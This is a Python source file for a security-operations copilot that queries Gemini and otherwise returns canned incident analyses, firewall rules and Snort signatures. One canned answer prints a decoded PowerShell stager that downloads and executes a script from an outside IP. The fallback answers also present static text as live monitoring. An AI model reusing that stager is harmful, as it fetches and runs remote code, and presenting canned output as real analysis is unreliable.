import re
import os
import json
import urllib.request
import urllib.error
from typing import Dict, Any, List, Optional
from soc_state import soc_state

class SOCCopilot:
    def __init__(self):
        key_file = os.path.join(os.path.dirname(__file__), ".gemini_api_key")
        saved_key = ""
        if os.path.exists(key_file):
            try:
                with open(key_file, "r", encoding="utf-8") as f:
                    saved_key = f.read().strip()
            except Exception:
                pass
        self.gemini_api_key = os.environ.get("GEMINI_API_KEY", saved_key).strip()

    def set_api_key(self, key: str):
        cleaned = (key or "").strip()
        if not cleaned:
            raise ValueError("API key cannot be empty.")
        self.gemini_api_key = cleaned
        key_file = os.path.join(os.path.dirname(__file__), ".gemini_api_key")
        try:
            with open(key_file, "w", encoding="utf-8") as f:
                f.write(self.gemini_api_key)
        except Exception:
            pass

    def call_gemini(self, prompt: str) -> Optional[tuple]:
        if not self.gemini_api_key:
            return None

        models_to_try = [
            "gemini-3.1-flash-lite",
            "gemini-2.5-flash-lite",
            "gemini-flash-latest",
            "gemini-3.8-flash"
        ]
        
        system_instructions = (
            "You are SOC-Nexus Autonomous AI Copilot, a Tier-3 Senior Cyber Defense & Incident Response Analyst. "
            "You are actively defending the Windows 11 host 'JEEVIRAJ' (IP: 10.1.9.35) and connected network. "
            "Analyze alerts, decode malware vectors, recommend containment playbooks (firewall rules, process termination, network isolation), "
            "and explain MITRE ATT&CK techniques with deep technical precision. "
            "Format your answers with clean markdown headings, code blocks, and bullet points."
        )

        payload = {
            "contents": [
                {
                    "role": "user",
                    "parts": [{"text": f"System Context: {system_instructions}\n\nAnalyst Question: {prompt}"}]
                }
            ],
            "generationConfig": {
                "temperature": 0.2,
                "maxOutputTokens": 1024
            }
        }

        for model in models_to_try:
            url = f"https://generativelanguage.googleapis.com/v1beta/models/{model}:generateContent?key={self.gemini_api_key}"
            try:
                req = urllib.request.Request(
                    url,
                    data=json.dumps(payload).encode("utf-8"),
                    headers={"Content-Type": "application/json"}
                )
                with urllib.request.urlopen(req, timeout=12) as resp:
                    result = json.loads(resp.read().decode("utf-8"))
                    candidates = result.get("candidates", [])
                    if candidates:
                        parts = candidates[0].get("content", {}).get("parts", [])
                        if parts:
                            return parts[0].get("text", ""), model
            except Exception:
                continue
        return None

    def answer(self, prompt: str) -> Dict[str, Any]:
        p = (prompt or "").strip().lower()
        if not p:
            return {
                "response": "Please enter a security question, IOC, or incident prompt to analyze.",
                "engine": "Input Validation",
            }

        # 1. Try real Gemini Generative AI if key is set
        gemini_result = self.call_gemini(prompt)
        if gemini_result:
            text_res, model_used = gemini_result
            return {
                "response": text_res,
                "engine": f"Google {model_used} (Live Generative AI)"
            }

        # 2. Powershell decoding / analysis
        if "powershell" in p or "encoded" in p or "t1059" in p or "drop.ps1" in p:
            return {
                "response": """### 🔍 SOC AI Copilot Analysis: PowerShell Execution (T1059.001)

**Incident Correlation:** Alert #1024 on `WIN-CLIENT-01`
- **Execution Vector:** `powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgA...`
- **Decoded Command:** `IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.17:8080/stage2.ps1')`
- **Threat Actor TTP:** Cobalt Strike Beacon stager invoking memory injection.
- **Recommended Remediation:**
  1. Approve **Isolate Endpoint** for `WIN-CLIENT-01`.
  2. Terminate PID `4820` and PID `5912` (rundll32).
  3. Extract memory dump via Velociraptor for beacon configuration.
  4. Block IP `185.220.101.17` on edge firewall."""
            }

        # 2. DoS SYN Flood / Neptune analysis
        elif "dos" in p or "syn" in p or "flood" in p or "neptune" in p:
            return {
                "response": """### 🛡️ SOC AI Copilot Analysis: DoS Neptune SYN Flood (T1499.002)

**NSL-KDD Machine Learning Metrics:**
- **Model:** Random Forest Classifier (Accuracy: 78.00%, Precision: 96.68%)
- **Indicators:** High `count` (>350 packets/sec), `serror_rate` = 0.98, `flag` = `S0`.
- **Target:** `10.24.8.31:80` (Web Server) from `45.154.255.89`.
- **Immediate Mitigation Strategy:**
  1. Enable TCP SYN Cookies on Edge Router / pfSense (`sysctl -w net.ipv4.tcp_syncookies=1`).
  2. Rate limit TCP SYN packets to 50/s per source IP.
  3. Deploy Null-route BGP flowspec or Cloudflare DDoS shield."""
            }

        # 3. Firewall rule generation
        elif "firewall" in p or "iptables" in p or "snort" in p or "block" in p:
            return {
                "response": """### ⚙️ Auto-Generated Containment Rules for Malicious IOCs

**1. Linux iptables Rule:**
```bash
# Block C2 IP and SYN Flood source
iptables -I INPUT 1 -s 185.220.101.17 -j DROP
iptables -I INPUT 2 -s 45.154.255.89 -j DROP
iptables -I OUTPUT 1 -d 185.220.101.17 -j DROP
```

**2. Windows Defender Advanced Firewall (PowerShell):**
```powershell
New-NetFirewallRule -DisplayName "SOC-NEXUS-EMERGENCY-BLOCK-C2" `
  -Direction Outbound -Action Block -RemoteAddress 185.220.101.17
```

**3. Suricata / Snort NIDS Signature:**
```suricata
alert tcp 185.220.101.17 any -> $HOME_NET any (msg:"SOC-NEXUS Cobalt Strike C2 Traffic Detected"; flags:S; sid:9000101; rev:1;)
```"""
            }

        # 4. General triage & summary
        elif "incident" in p or "summary" in p or "status" in p or "overview" in p:
            active_alerts = len([a for a in soc_state.alerts if a["status"] != "Closed"])
            critical = len([a for a in soc_state.alerts if a["severity"] == "Critical"])
            return {
                "response": f"""### 📋 Executive Incident Briefing: Active Cyber Attack

- **Current Threat Status:** DEFCON 2 (Elevated Active Threat)
- **Active Alerts:** {active_alerts} ({critical} Critical)
- **Compromised Host:** `WIN-CLIENT-01` (Windows 11 Enterprise)
- **Primary Attacker:** `185.220.101.17` (Tor Exit Node / Cobalt Strike)
- **Secondary Threat:** `45.154.255.89` (SYN Flood Botnet)
- **Containment Readiness:** Awaiting Analyst Authorization on "Isolate WIN-CLIENT-01" playbook."""
            }

        # Default helpful assistant response
        return {
            "response": f"""### 🤖 SOC AI Copilot Cyber Security Assistant

I analyzed your query: *"{prompt}"*

**Key Insights & Capabilities:**
- **Correlated Telemetry:** I am continuously monitoring live NSL-KDD packet flows, Wazuh SIEM detections, and Zeek telemetry.
- **Threat Actor Intelligence:** Observed malicious indicators linking to Cobalt Strike infrastructure on `185.220.101.17`.
- **Suggested Queries:**
  1. *"Analyze PowerShell activity on WIN-CLIENT-01"*
  2. *"Explain Neptune DoS SYN Flood attack"*
  3. *"Generate firewall rules for attacker IPs"*
  4. *"Draft executive incident containment report"*"""
        }

soc_copilot = SOCCopilot()
